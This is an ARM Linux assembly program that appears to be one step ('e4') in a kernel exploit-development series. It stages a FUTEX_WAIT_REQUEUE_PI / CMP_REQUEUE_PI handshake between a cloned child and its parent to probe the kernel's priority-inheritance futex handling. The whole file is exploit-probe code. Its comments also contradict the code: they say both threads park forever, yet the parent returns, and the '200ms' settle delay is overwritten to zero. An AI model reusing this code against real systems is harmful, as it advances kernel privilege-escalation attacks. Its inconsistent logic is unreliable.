.arm
.syntax unified
.global _start
@ e4: handshake, short settle, child exits, parent RETURNS IMMEDIATELY to report the page.
@   No parent LOCK_PI (F141-B says that alone is fatal). Parent does CMP_REQUEUE_PI.
@   Child does FUTEX_WAIT_REQUEUE_PI. Then BOTH park forever.
@   If this survives -> the handshake is EXECUTABLE and F132's closure is refuted.
@ res: 0c mmap 10 clone_ret 18 cmp_ret 1c child_wait 20 child_mark 24 parent_hb 28 child_hb
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #16
1:  str r2, [r11, r2]
    add r2, r2, #4
    subs r3, r3, #1
    bne 1b
    str r11, [r11, #0x0c]
    @ parent 500ms heartbeat ts at 0x110
    mov r2, #0
    str r2, [r11, #0x110]
    movw r2, #0x12D0
    movt r2, #0x0007
    str r2, [r11, #0x114]
    @ child WAIT_REQUEUE_PI 5s timeout ts at 0x120
    mov r2, #5
    str r2, [r11, #0x120]
    mov r2, #0
    str r2, [r11, #0x124]
    @ child 500ms heartbeat ts at 0x130
    mov r2, #0
    str r2, [r11, #0x130]
    movw r2, #0x12D0
    movt r2, #0x0007
    str r2, [r11, #0x134]
    @ clone
    mov r0, #0
    movw r1, #0x0000
    movt r1, #0x0002
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r10, r0
    movw r6, #0x0000
    movt r6, #0x0002
    add r6, r10, r6
    movw r0, #0x0f00
    movt r0, #0x003d
    mov r1, r6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    str r0, [r11, #0x10]
    cmp r0, #0
    beq child
    @ PARENT: wait 300ms (child enters WAIT_REQUEUE_PI), then CMP_REQUEUE_PI, then park forever
    mov r2, #0
    str r2, [r11, #0x140]
    movw r2, #0xA300
    movt r2, #0x11E1
    str r2, [r11, #0x144]
    add r0, r11, #0x140
    mov r1, #0
    mov r7, #162
    svc #0
    @ CMP_REQUEUE_PI(uaddr1=0, op=13, val=0, nr_wake=1, uaddr2=4, val3=0)
    add r0, r11, #0
    mov r1, #13
    mov r2, #0
    mov r3, #1
    add r4, r11, #4
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x18]
    @ P lock was never taken; if the proxy lock transferred, drop it
    add r0, r11, #4
    mov r1, #7
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x38]
    @ settle 200ms then return
    mov r2, #0
    str r2, [r11, #0x150]
    movw r2, #0x30D4
    movt r2, #0x0001
    mov r2, #0
    str r2, [r11, #0x154]
    add r0, r11, #0x150
    mov r1, #0
    mov r7, #162
    svc #0
    mov r2, #1
    str r2, [r11, #0x24]
    mov r0, r11
    b out
child:
    movw r8, #0xBEEF
    movt r8, #0xDEAD
    str r8, [r11, #0x20]
    @ FUTEX_WAIT_REQUEUE_PI(uaddr1=0, op=9, val=0, ts=0x120, uaddr2=4, val3=0)
    add r0, r11, #0
    mov r1, #9
    mov r2, #0
    add r3, r11, #0x120
    add r4, r11, #4
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x1c]
    @ if we own the PI lock, release it
    add r0, r11, #4
    mov r1, #7
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x3c]
    mov r8, #100
    str r8, [r11, #0x28]
    mov r0, #0
    mov r7, #1
    svc #0
out:
    pop {r4-r11, pc}
